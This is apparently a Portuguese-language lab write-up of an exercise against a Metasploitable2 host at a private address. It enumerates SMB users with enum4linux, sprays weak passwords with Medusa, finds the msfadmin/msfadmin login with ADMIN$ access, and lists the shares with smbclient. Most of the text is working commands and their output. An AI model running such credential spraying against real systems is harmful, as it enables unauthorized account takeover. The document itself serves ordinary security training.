# Teste 3 — Enumeração de Usuários + Password Spraying em SMB

**Alvo**: `172.18.71.128:139/445` (Samba 3.0.20-Debian, workgroup WORKGROUP)
**Ferramentas**: enum4linux (enumeração) + Medusa (password spraying)

## Etapa 1 — Enumeração de usuários

```bash
enum4linux -a 172.18.71.128 | tee enum4_output.txt
less enum4_output.txt
```

- `-a`: executa todas as verificações simples do enum4linux (enumeração de usuários, grupos, shares, política de senha, etc.)
- A saída foi salva em `enum4_output.txt` (via `tee`) para consulta e registro posterior

A enumeração permitiu identificar usuários válidos no sistema alvo, usados na montagem da wordlist da etapa seguinte.

## Etapa 2 — Password spraying

Diferente de um ataque de força bruta tradicional (muitas senhas contra um usuário), **password spraying** testa **poucas senhas contra muitos usuários** — técnica que reduz o risco de bloqueio de conta por excesso de tentativas, já que cada usuário individualmente recebe poucas tentativas.

### Wordlists

```bash
echo -e 'user\nmsfadmin\nservice' > smb_users.txt
echo -e 'password\n123456\nWelcome123\nmsfadmin' > senhas_spray.txt
```

- `smb_users.txt`: 3 usuários (user, msfadmin, service) — baseados na enumeração prévia
- `senhas_spray.txt`: 4 senhas comuns/fracas (password, 123456, Welcome123, msfadmin)

### Comando de ataque

```bash
medusa -h 172.18.71.128 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

- `-M smbnt`: módulo SMB do Medusa
- `-t 2`: 2 threads de senha por usuário (menor paralelismo por conta, característico de spraying)
- `-T 50`: 50 hosts em paralelo (não relevante aqui com apenas 1 alvo, mas documentado por completude do comando usado)

### Resultado

```
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: user ... Password: password ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: user ... Password: 123456 ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: user ... Password: Welcome123 ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: user ... Password: msfadmin ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: msfadmin ... Password: password ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: service ... Password: password ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: msfadmin ... Password: 123456 ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: service ... Password: 123456 ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: msfadmin ... Password: Welcome123 ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: msfadmin ... Password: msfadmin ...
ACCOUNT FOUND: [smbnt] Host: 172.18.71.128 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: service ... Password: Welcome123 ...
ACCOUNT CHECK: [smbnt] Host: 172.18.71.128 ... User: service ... Password: msfadmin ...
```

✅ **Credencial válida encontrada**: `msfadmin` / `msfadmin`, com **acesso administrativo confirmado** ao share `ADMIN$` (`SUCCESS (ADMIN$ - Access Allowed)`) — ou seja, não só a autenticação funcionou, como a conta possui privilégios elevados no compartilhamento administrativo.

## Validação manual — listagem de shares

```
$ smbclient -L //172.18.71.128 -U msfadmin
Password for [WORKGROUP\msfadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE
```

A listagem confirma o acesso autenticado e expõe compartilhamentos sensíveis, incluindo o diretório home do usuário (`msfadmin`) e o compartilhamento `tmp` (com o comentário revelador "oh noes!", característico do Metasploitable2).
